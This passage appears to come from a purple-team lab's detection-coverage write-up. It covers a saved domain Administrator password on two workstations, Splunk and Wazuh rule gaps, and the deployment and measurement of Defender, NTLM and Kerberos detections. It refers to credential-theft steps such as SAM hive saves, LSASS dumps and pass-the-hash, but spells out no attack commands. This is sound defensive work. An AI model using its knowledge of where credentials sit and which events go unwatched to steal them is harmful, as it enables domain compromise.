Three of those logons are by `Administrator` and come from the two attacked workstations. The workstations record the other half,
as `4648`: a password that does not belong to the session was used.

```
index=main earliest="10/31/2026:00:00:00" latest=now
    ((host=HYDRA-DC EventCode IN (4720,4724,4728,4732,4738,4756)) OR (EventCode=4672 Account_Name IN (fcastle,SQLService))
    OR ((host=SPIDERMAN OR host=THEPUNISHER) EventCode=4648 Account_Name=administrator))
| rex field=_raw "Target Server Name:\s+(?<server>\S+)"
| rex field=_raw "Additional Information:\s+(?<info>\S+)"
| rex field=_raw "Process ID:\s+(?<pid>\S+)"
| eval day=strftime(_time,"%m-%d"), clock=strftime(_time,"%H:%M:%S"), from_user=mvindex(Account_Name,0),
    for_user=coalesce(mvindex(Account_Name,1),"-"), group=coalesce(Group_Name,"-"), server=coalesce(server,"-"),
    info=coalesce(info,"-"), pid=coalesce(pid,"-"), admin=if(like(_raw,"%SeTakeOwnershipPrivilege%"),"YES","-"),
    nov6=if(day="11-06",clock,null()), dec4=if(day="12-04",clock,null())
| stats count values(nov6) as nov6 values(dec4) as dec4 min(_time) as first max(_time) as last
    by EventCode host from_user for_user group server info pid admin
```

156 events. Two of the rows are the password being used by Windows itself:

| Host | Session of | Password of | For | Process | Times | First and last | On 6 November |
| ---- | ---------- | ----------- | --- | ------- | ----- | -------------- | ------------- |
| THEPUNISHER | `frankcastle` | `administrator` | `cifs/HYDRA-DC` | `0x4` | **59** | 31 Oct 19:21, 28 Dec 15:59 | 09:14, 09:21, 09:30, 15:23:49, 19:40:06 |
| SPIDERMAN | `peterparker` | `administrator` | `cifs/HYDRA-DC` | `0x4` | **20** | 31 Oct 19:21, 6 Dec 04:43 | 12:05:26 |

`cifs` is a shared folder, and process `0x4` is Windows and not a program. The session belongs to a local user, the password to the
domain's Administrator, and it goes on for weeks and across restarts. So the password is saved, and Windows uses it whenever that
folder is needed. The other `4648` rows are not counted. They name a program, or the DC by its full name, and look like passwords
typed in by hand.

On THEPUNISHER [v3 had read it out of memory, in clear](../v3/investigations/CASE-05-lsass-access.md#5-verdict). The picture there shows
the place, Credential Manager, and the name it is saved for, `HYDRA-DC`. Why it was there was not asked. On SPIDERMAN it is concluded
from the pattern, and since 6 December the pattern is gone, so whether it is still saved there is not known. `cmdkey /list` would show
it on both, and was not run.

**What it means.** Whoever gets into the session of `peterparker`, an ordinary user, has the domain controller's own Administrator
within reach, with nothing to guess and nothing to crack. No run tried it. No control that v4 applied covers it either: LSA protection
guards the memory and not the use of a saved password, and Protected Users was given to `fcastle` and `SQLService` only.

**Whether the attack used it.** Nothing shows that it did. SPIDERMAN used it once that day, at 12:05:26, and [the implant's first
connection that held](#both-c2-rules-fired-on-reconnects-and-neither-saw-a-session) came at 12:09:08. The implant ran as
`SPIDERMAN\peterparker` at medium integrity (Sysmon `EventCode=1`, 12:04:15 and 12:05:08). At 15:23 there was no implant on
THEPUNISHER yet. The use at 19:40 falls inside its nine-hour session and cannot be told from the ordinary ones.

**It answers an older question.** The ticket of `administrator` for `cifs/HYDRA-DC` that [phase 6](#phase-6---pass-the-ticket-no-coverage-same-as-before---and-a-clean-three-step-trace-behind-the-silence)
found on SPIDERMAN on 4 December was issued at 03:23:46. The `4648` is there one second later, from the session of `peterparker`.

**What is left.** No rule reads `4648`: none of this lab's Splunk, Sigma or Wazuh rules, and none of the 167 rule files that come with
Wazuh 4.12. And `4672`, the event for a logon with administrator rights, has no row for either account on any host, although
`SQLService` opened a remote session on THEPUNISHER at 12:23. Either it is not written or it does not arrive. Wazuh reads the same
event with a rule of its own, `67028`, so one search there would tell. It was not run.

## Still owed to this matrix

**The small questions still open on 28 December 2026, in one place.** None of them changes a verdict. The larger things
are in [the risk register](risk-register.md#left-open-on-28-december).

- What the single `4625` at 01:55 on 10 November was ([bundle 4a](#why-the-cell-is-marked-partial-and-the-prediction-for-the-re-run)).
- ~~Who asked for the second ticket found on SPIDERMAN on 4 December, `administrator` for `cifs/HYDRA-DC`, issued at
  03:23:46 ([phase 6](#phase-6---pass-the-ticket-no-coverage-same-as-before---and-a-clean-three-step-trace-behind-the-silence)).~~
  **Answered 29 December 2026:** Windows did, with [a saved password](#the-password-of-the-domain-administrator-was-saved-on-both-workstations).
- Two from that answer: `cmdkey /list` on both workstations, and whether `4672` reaches the index at all.
- Who ran the `reg save` to `C:\Temp\sam.hive` that Defender flagged at 14:49:50 on the same day, and two checks: Defender's
  quarantine record, and `update3.exe` by hash ([phase 10](#phase-10---scheduled-task-persistence-thepunisher-frankcastle---measured-4-dec-2026)).
- Whether `#7` returned the `reg save` on SPIDERMAN at 17:23:57 on 4 December ([phase 8](#phase-8---lsass-access-sharpkatz-via-execute-assembly---measured-4-dec-2026)). It alerted at
  17:30 with 14 rows, which fits, and the hosts in them were not read.
- Two more [from the alerts of 4 to 6 December](#the-alert-history-of-4-to-6-december-read-28-december-2026): what connected before 03:30 on
  4 December, and what the four rows of `#6` were on 6 December.
- `useACK` on the forwarders, and a rule that knows which channels each host should send. Both are described below.

**New, from the 22 December measurements - three loose ends, none blocking.** The first is which guest
makes the five-minute IPv6 check that [set the stalls off](#what-sets-it-off); with the NAT's IPv6 off
that is a matter of record rather than repair. The second is a gap: **no rule in the estate reads `4616`
or `6005`**, and `grep` over `detections/` finds neither. A clock moved by more than a few seconds is
worth an alert in its own right, and the lab's own guests do it by days. But those events would not be
enough, since five of the DC's resumes left none in the index. A rule on the trip itself, the median of
`_indextime - _time` by host and sourcetype, would have caught every lag of an hour or more in
[the table](#which-days-this-reaches-and-which-it-does-not), and it is the per-input check that
[the telemetry gap section](#two-gaps-in-the-detection-estate-from-one-fault) asks for. The third is why
Splunk loses records when the DC resumes from a suspend.
[The two losses measured](#which-days-this-reaches-and-which-it-does-not) are outside step 7. Indexer
acknowledgment, `useACK` on the forwarder, is the setting made for records lost in transit; whether it
is off here was not read, and turning it on changes the estate, so it waits until after step 9. (Step 9 is over. It was not
tried by 28 December.)

**New, from bundles 4a and 4b - a rule on the NTLM path, in both directions.** Lever 4 prevents RC4
Kerberos and leaves `4776` as the only trace of the authentication that happens instead; Protected
Users then refuses that authentication and writes `4625` and `4776` at `0xC000006E`. `grep -rn`
over `detections/` finds no rule for `4776`, for `4625`, or for `0xC000006E`. So the estate now
cannot see either the fallback succeeding or the fallback being blocked - the success path and the
control that closes it are both uninstrumented. One rule covers both: NTLM authentication for an
account that should not be using it, split by result code. This outranks the four fixes held for
step 8, because those cover cases the estate already partially sees and this covers two it does not
see at all.

**New, from bundle 5b - a rule on `5007`, Defender configuration changes.** Disabling or weakening
a protection setting is a standard attacker step, and Microsoft's own event text says to treat an
unexpected one as possible malware. The population exists on all three hosts and nothing reads it.
The rule should fire on **weakening** specifically - `5007` also carries signature-update noise, so
it needs the old-value / new-value pair parsed rather than a bare event count. It proved its worth
on the day it became available, by catching an unintended change to the DC's own configuration.

A second item from the same finding: **`#13` needs a note in its own description** saying that
after lever 4 its silence is expected and does not indicate absence of attack. Its current text,
"after AES enforcement every `0x17` is an anomaly - threshold inverts", is true and useless at the
same time, because enforcement removes the population it inverts the threshold on.

**Correction, 5 Dec 2026 - the two rules above are not owed, they are written.** Both paragraphs
read as if the NTLM path rule and the `5007` rule do not exist yet. They were written and verified
by query on 10 Nov 2026 (`[Purple - NTLM Authentication Path (fallback success and policy denial)]`
and `[Purple - Defender Protection Setting Weakened (5007)]` in `savedsearches.conf`), shipped
`enableSched = 0` on purpose, each description containing some form of the phrase "it goes live at
step 8." A third rule from the same 10 Nov session, `[Purple - Defender Threat Detected or
Remediated (1116/1117)]`, exists for the same reason and carries the same note. Step 8 has now
happened (4 Dec 2026). What is actually still owed is deploying the three - `enableSched = 1` on
the instance - and giving each a cell in this matrix, which has not been done for any of them;
writing them is finished.

**Checked against the index, 6 Dec 2026 - the two Defender rules are not blocked, and the reading
that said they were is kept here because of the way it was wrong.** Both
`[Purple - Defender Protection Setting Weakened (5007)]` (`savedsearches.conf:452`) and
`[Purple - Defender Threat Detected or Remediated (1116/1117)]` (`:496`) read
`source="WinEventLog:Microsoft-Windows-Windows Defender/Operational"`. The per-source breakdown in
[`config/README.md`](../config/README.md) does not list that channel, which reads as though the
forwarders never send it; and the Phase 10 Defender finding above was in fact assembled from
`Get-MpThreatDetection` on the host rather than from the index, which looks like confirmation of
it. Together they make a tidy conclusion that both rules could never fire. The index says
otherwise:

| Query | Result |
| ----- | ------ |
| `index=* source="WinEventLog:Microsoft-Windows-Windows Defender/Operational" earliest=-60d latest=now \| stats count` | **2,706** |
| `\| tstats count where index=* by source \| search source=*Defender*`, 30 days | one source, **1,364** |

**The channel arrives, and has been arriving.** Grouping the same 60 days by host as well as by
`_indextime` says when each host's input started, and it is not one date:

| Host | Events, 60 days | Oldest event | First indexed |
| ---- | --------------- | ------------ | ------------- |
| THEPUNISHER | 838 | 2026-10-22 14:33:31 | **2026-10-22 14:41:03** |
| HYDRA-DC | 982 | 2026-10-14 12:54:18 | **2026-11-10 04:12:36** |
| SPIDERMAN | 888 | 2026-10-14 13:02:06 | **2026-11-10 04:12:51** |

That column sums to 2,708 against the 2,706 in the table above it, and the two-event difference is
the window rather than a miscount: both queries end at `now` and this one was run later, with the
channel still live on all three hosts (THEPUNISHER's newest event at `2026-12-06 01:30:58`,
HYDRA-DC's at `02:26:23`). Any total here is a reading, not a constant.

THEPUNISHER's input started on 22 October and its history begins seven and a half minutes
before it, at the tail of the channel. HYDRA-DC's and SPIDERMAN's started on 10 November,
fifteen seconds apart, and their histories begin four weeks earlier. Those two facts account
for the 1,360-event spike in the by-day breakdown, and it decomposes exactly: 734 from
HYDRA-DC, 519 from SPIDERMAN, 107 from THEPUNISHER. One action, two hosts, four weeks of
backlog pulled in behind it. That the inputs were configured to read from different points is
inferred from those two columns and not from any input file; what is measured is that one
host's history starts at its own input and two hosts' histories start well before theirs.

**This settles the `config/README.md` question, and against the reading that produced it: the
original wording of this section was right and the elaboration that replaced it was wrong.** That
table covers one host, THEPUNISHER, and it was taken while diagnosing why that host stopped
appearing in Splunk after a Sysmon redeployment on it. The earliest redeployment in that file is
25 October and it explicitly excluded THEPUNISHER, so the table cannot predate 25 October and is
after 22 October whatever its exact date - by which point THEPUNISHER's Defender channel was
being collected and indexed.

Two readings of its silence were left open here at first: either the table is not an inventory
of configured inputs, or the channel emitted nothing in the window the search covered, Defender
events being sparse on a quiet host. Counting settles it. THEPUNISHER's Defender events by day,
22 to 31 October: **23, 12, 19, 34**, then nothing recorded on 26 to 28 October, then **66, 55,
24** - **233 in all**. Both candidate dates for the table fall inside that, with 34 events on
25 October and 66 on 29 October. And the table is introduced in that file as everything the host
**had ever sent**, grouped by source, so it is cumulative rather than windowed, and even a day
with no Defender events would still carry the source forward from the 88 logged before it.
**The table is demonstrably not a complete per-source inventory**, which is what this section
needed, and it is now a measurement rather than the better of two guesses.

Why the channel is missing from it is not explained and is left open. The consequence reaches
past this section: [`config/README.md`](../config/README.md) is where this lab goes to learn
which channels are forwarded, and it is incomplete in a way that reads as authoritative.
~~Correcting it there is owed and is not done here.~~ Done 28 December 2026: the channels of all three hosts are
[on the topology page](infrastructure/topology.md#what-each-machine-sends), and that file says what its table is.

**The grouping also turns up a gap this section was not looking for.** Nothing in the 60-day
window was indexed from this channel on any host before 22 October, and between 22 October and
10 November exactly one host of three had it. For those nineteen days HYDRA-DC and SPIDERMAN
were generating Defender events that no input was collecting, and that window contains the
30 October full kill-chain re-run and **the 6 November before-run of this very matrix**. The
10 November backfill recovered the data - a search today finds those events, back to 14 October
on both hosts - but a backfill cannot recover a detection opportunity. Nothing could have
alerted on them while they sat in a channel with no input pointed at it.

What that did **not** do is corrupt a mark. The before-run's fifteen attack-facing searches do not
include either Defender rule, so no cell in the before column reads that channel and none was
measured against the two hosts that were missing from it. The hazard is what it would have done
had such a cell existed: the query would have returned nothing for HYDRA-DC and SPIDERMAN, the
mark would have gone down as silent, and the backfill four days later would have quietly made the
index disagree with the matrix. That is worth recording precisely because it did not happen here.

The standing gap it points at is narrower and real. `Purple - Telemetry Gap` watches for a channel
that **stops**; the `ossec.conf` and `ProcessAccess` holes in
[`config/README.md`](../config/README.md) were channels that were **never wired**, as was the v2
`NetworkConnect` gap on `C:\Temp\`. This is the second kind again, and nothing in this repo
watches for it: every pipeline check here needs a baseline of arriving events to notice their
absence, which a channel that never started does not have. A per-host, per-channel
expected-inputs list is the only thing that catches it, and there is not one. Carried to the v4
task list rather than fixed here.

The 4 December day itself, by event code: `5007` **201**, `1116` **39**, `1117` **20**, plus
smaller counts of eleven other codes. The Phase 10 remediation is in the index, which is what the
claim above needed.

One thing that falls out of those numbers and is worth carrying into the deployment: **201
`5007`s in a single day.** Whatever else `[Purple - Defender Protection Setting Weakened (5007)]`
does when it is scheduled, it will not be quiet, and that volume wants a look before
`enableSched = 1` rather than after.

The Phase 10 route through `Get-MpThreatDetection` was a matter of nobody having searched the
index, which is what the paragraph under the Phase 10 table already says - it is not evidence of
absence. Deployment really is the whole of what is owed, for all three rules.

**Deployed and measured on the instance, 26 December 2026.** The pack at `59734f7` was installed on
the Splunk host as an app upgrade through Splunk Web, the previous app backed up outside `etc/apps/`,
and `| rest` reads back 21 searches with 17 scheduled. The Wazuh `local_rules.xml` from the same
commit loaded with `wazuh-analysisd -t` clean and `analysisd` running. Each of the three held rules
was then run verbatim over a window containing its events:

| Rule | Window | Result | Mark |
| ---- | ------ | ------ | ---- |
| `5007` Protection Setting Weakened | 30 Oct - 26 Dec | three rows, all 10 Nov: `PUAProtection` `0x1 -> 0x0` on HYDRA-DC `04:28:55`, SPIDERMAN `04:36:31`, THEPUNISHER `04:36:28` - the bundle-5b weakening the rule was written for | M - ✓ fires |
| `1116/1117` Threat Detected or Remediated | 30 Oct - 26 Dec | 27 rows at Severe/High: the Taskmgr and `comsvcs` LSASS dumps, the `reg save` and VSS credential-hive dumps, the Sliver and Mimikatz behaviour detections, and an AMSI catch of a PowerShell LSASS dumper. One row, `Trojan:Win32/RegistryExfil.A` on SPIDERMAN, is `detected` with no `remediated` stage and a blank action - a detection Defender did not act on, which is the case the rule keeps `1116` and `1117` grouped to surface | M - ✓ fires |
| `NTLM Authentication Path` | 30 days to 26 Dec | held unscheduled (`enableSched = 0`) by measurement, not preference: 28 `4776` rows, 27 of them `administrator` NTLM successes over nine days whose source was not split out, so scheduled as written it would alert on each. It goes live once that source is excluded by host, not by dropping `administrator` from the watch list - both workstations share a local Administrator hash and a `4776` for a local account is written on the workstation itself, which is the pass-the-hash case the rule exists to see | M - held |

> **Found the same evening:** the source is [the DC's own screen being unlocked](#the-ntlm-source-is-the-dcs-own-screen-being-unlocked), 27 of 27, and the rule
> reads the wrong field for it. The fix is named there and ~~waits for the next deployment~~ was deployed on 28 December.

The `5007` volume flagged above is handled by the rule's own logic, not deferred: over the 30 days
to 26 December the shipped `WEAKENED`-direction search returns nothing, and over 10 November it
returns the three `PUAProtection` weakenings (the strengthenings are filtered out by design), so
"201 a day" is raw `5007` and not what this search emits. Of the four held step-8 fixes in the table
below, `#2`, `#10` and `#12` are on the instance and verified the same day: `#10` no longer returns
the `Sysmon64.exe` false positive while still catching the 6 November `notepad.exe` read, and `#12`
tables `Account_Locked_Out_Name` with `tstark` in it. `#13` carries only the description note. One
measurement taken on the way corrects this matrix's own `#2` coverage claim, and is written up
separately because it overturns a conclusion rather than filling a cell: the shipped `#2` carries
`| where beacons > 5`, so run verbatim it returns SPIDERMAN alone in both the before run and step 7,
and THEPUNISHER's single connect clears neither `#2` nor `#14` - the "one endpoint each" pairing in
the before-run `#2` section and in CASE-05 was measured with that threshold removed.

**What this leaves is a sharper point than the one it replaces.** Defender's remediation of Phase
10's persistence was sitting in the SIEM the whole time. What stood between this lab and catching
it automatically was not a missing sensor, a missing input or a missing rule - the rule is written
and its data is indexed - but the single line `enableSched = 0`. That is the cheapest gap in this
column to close, and the uncredited control success above is the evidence of what it costs.

Two things this column does not yet have, recorded so they are not discovered later as gaps.

**The remaining layer coverage.** The Splunk table is one of four layers, and
[the other three are now measured](#the-other-three-layers-measured-6-nov-2026) for phases 1, 2,
4, 11 and 12. ~~What is still missing is the same three layers for the phases the second pass did
not run - 5, 6, 7, 8, 9, 10 - and that is owed by the session that measured those.~~ The rest was
[measured on 26 December 2026](#the-before-columns-other-three-layers-phases-5-to-10), except Suricata,
which cannot be.

**Shipped detection content still without a cell,** as of 6 November (since 28 December 2026 every search has
[an end state](#the-end-state-of-every-search)):

| Layer | Shipped | Cells here |
| ----- | ------- | ---------- |
| Splunk saved searches | 15 attack-facing | 12 measured, 3 N/E |
| [Sigma, host](../detections/sigma/sigma_rules.yml) | 10 | none |
| [Sigma, network / Zeek](../detections/sigma/v3_ndr.yml) | 3 | 1 observed firing (Kerberoast, phase 4) |
| [Wazuh](../detections/wazuh/local_rules.xml) | 7 custom | 2 observed firing (`100200`, `100210`); `92203`, `92207`, `92110` and `60205` are Wazuh's own rules (corrected 26 Dec 2026) |

**Two phases have shipped detection and no row in this matrix at all.** `v3_ndr.yml` carries
*WinRM Lateral Movement - East-West 5985*, which is phase 7; and the implant drop into `C:\Temp`
is caught by Wazuh `92203` ~~and `92213`, the latter at level 15 - the loudest single event the
chain produced~~ ([corrected 26 December](#92213-at-level-15-is-powershell-starting-not-the-implant)). Neither has a row, because the table was built from the Splunk app's rule list
and no Splunk search covers either. A reader checking coverage by this table would conclude the
lab has nothing for lateral movement or for implant drop, and it has both. (Since 28 December 2026 a Splunk search
[covers WinRM as well](#the-other-rules-over-60-days), and another reads
[Defender's upload of a file it does not know](#the-126-mb-upload-was-defender-sending-the-labs-implants-to-microsoft).)

That is the structural lesson of this column, arrived at twice from opposite directions: **build
the next one from the shipped detection content, not from one tool's view of it.**

**The fixes this column earned, held until the comparison runs were done - now applied (26 Dec 2026).**
Five rules wanted changes that were deliberately held back, because changing a rule between the before
and after columns destroys the comparison those columns exist to make. All but `#6` (reconsidered) are
now deployed and verified on the instance; each is struck below as it landed:

| Rule | Change owed | Why it waits |
| ---- | ----------- | ------------ |
| ~~`#10` LSASS Access~~ | ~~exclude `C:\Windows\Sysmon64.exe`~~ - **deployed and verified 26 Dec 2026**: the 25 Dec `Sysmon64.exe` false positive on HYDRA-DC no longer fires, and the 6 Nov `notepad.exe` read still does | fired benignly after a DC Sysmon restart |
| ~~`#12` Verify Account Lockout~~ | ~~`Account_Locked_Out_Name`; drop `Caller_Computer_Name`~~ - **deployed and verified 26 Dec 2026**, now tables `tstark` | fired correctly, reported nothing usable |
| `#6` Spray Success | **reconsidered - see below** | the clock skew is produced by this lab's own revert procedure, not by the estate |
| ~~`#2` C2 Beacon~~ | ~~extend the OneDrive allowlist to `OneDrive\Update\OneDriveSetup.exe`~~ - **deployed and verified 26 Dec 2026** | a fourth OneDrive binary in a fourth directory shape |
| ~~`#15` Large Outbound Transfer~~ | ~~calibrate the placeholder threshold~~ - **measured against the second benign window, 4 Dec 2026, see [the step 8 section above](#step-8-benign-window-with-internet---rule-15-measured-4-dec-2026)** | the 10 MB threshold is kept, not changed - the recurring benign outlier (12.6 MB, one Azure upload) and the lowest true positive (14.3 MB) sit 1.7 MB apart, so no threshold separates them; the rule stands on destination attribution instead, not a number |
| ~~`#13` RC4 Anomaly~~ | ~~add `4768`~~ - **committed 9 Nov, deployed and verified on the instance 10 Nov 2026**, ahead of the others and deliberately | it is bundle 4's prerequisite: unfixed, AES enforcement would read silent-to-silent and the silence would mean "pointed at the wrong event" rather than "enforcement worked" |

~~`#13` is owed a positive test rather than a fix.~~ That test [is done](#8-12-and-13-over-60-days): the rule returned nine rows
while RC4 was still issued, and in step 7 a deliberate RC4 request was refused. The fix itself is past all
three checks - file, loaded rule, and returned events - which was the standard for the other fixes in this
table. `#2`, `#10` and `#12` met it on 26 December 2026.

`#15` differs from the other rows in this table: there is nothing left to change in the saved
search. The description was updated in `savedsearches.conf` the same day (4 Dec 2026) to
record the measurement; the threshold itself stays at 10 MB because no threshold would have done
the job, only destination attribution does. It is listed here, crossed out like `#13`, because it
was a held fix and is now closed - not because a number changed.

**Changed after all, 28 December 2026.** The threshold still stays. The output now names the destination and its share, the throttle
is per host and destination, and the rule is scheduled. The benign outlier in the row above
[was not benign](#the-126-mb-upload-was-defender-sending-the-labs-implants-to-microsoft).

**One measurement, not a fix: `60205`'s false-positive rate over a clean full day.** It is the
only thing detecting phase 2a, it is a generic built-in, and the number behind it is currently
7.5 hours of an idle lab because Wazuh was dead for the rest of the benign window. The window
cannot be re-run; a fresh day after 3 November 11:12 can. Until then the `#5` coverage claim
stands on the thinnest evidence in this document. **Measured 26 December 2026** over
[60 days and 21 lab days](#60205-silent-in-step-7-and-its-false-positives-counted): outside the attack runs it fired on one day only.

**Two rules are owed that do not exist, both for phases that ran.** Pass-the-Ticket has no
coverage in any layer - a `4768` for an SPN-holding account sourced from a workstation would state
it, and the ATT&CK layer already scores the technique 75 rather than claim otherwise. ~~And the
collection step at 16:24, 6.59 MB pulled back over WinRM, is caught by nothing: `#15` measures
bytes leaving an internal host, and this was internal-to-internal.~~ The second one is withdrawn,
because [there was no collection step](#the-1624-session-delivered-an-implant-and-nothing-was-collected).

One rule is owed that does not exist yet: **a Zeek rule on `KDC_ERR_C_PRINCIPAL_UNKNOWN`.** The
`#11` cell establishes that Windows structurally cannot see Kerberos enumeration on this estate
and Zeek sees all of it, and no shipped rule closes that. Writing it is the single cheapest
coverage gain available here, and it was held for the same reason as the five fixes: new detection
content between the columns changes what the after column measures. That hold ended with step 9.

**`#6`'s owed fix was withdrawn on 9 November.** The plan was to exclude `0x25`
(`KRB_AP_ERR_SKEW`) from its failure side, on the reading that benign clock skew satisfies the
rule's shape. Measuring the estate after a snapshot revert showed where the skew comes from: a
guest booting on the snapshot's clock emits `0x25` until `w32time` converges, and THEPUNISHER was
**5.76 days** behind the DC for about an hour after today's revert. The four `0x25` errors behind
`#6`'s false positive, and the alert it
[actually delivered](#the-alert-history-which-this-column-should-have-read-first) at 09:40 on
6 November, are that mechanism - [the full measurement is in the v4 plan](README.md).

So the rule is reporting a real anomaly. **Excluding `0x25` would suppress a signal this lab
generates every time it rolls a VM back**, which is worse than the false positive: the next
genuine skew - a failing NTP hierarchy, a VM paused and resumed, a host with a drifting RTC -
would also go unreported. The fix is to the revert procedure, not to the rule, and it is in the
plan's step 4. `#6` stays as shipped.

`#2` and `#15` are owed something beyond their own fix, and it is the same thing. Both have a
`dest`-shaped hole - `#2` because the CIM model returns `-` where the destination belongs, `#15`
because its output names ports and not the bytes behind them. In both cases the rule fires and
the analyst's first question is the one the output cannot answer. Neither is a tuning problem. (28 December
2026: closed for `#15`, whose output now names the destination and its share. `#2` still returns `-`.)
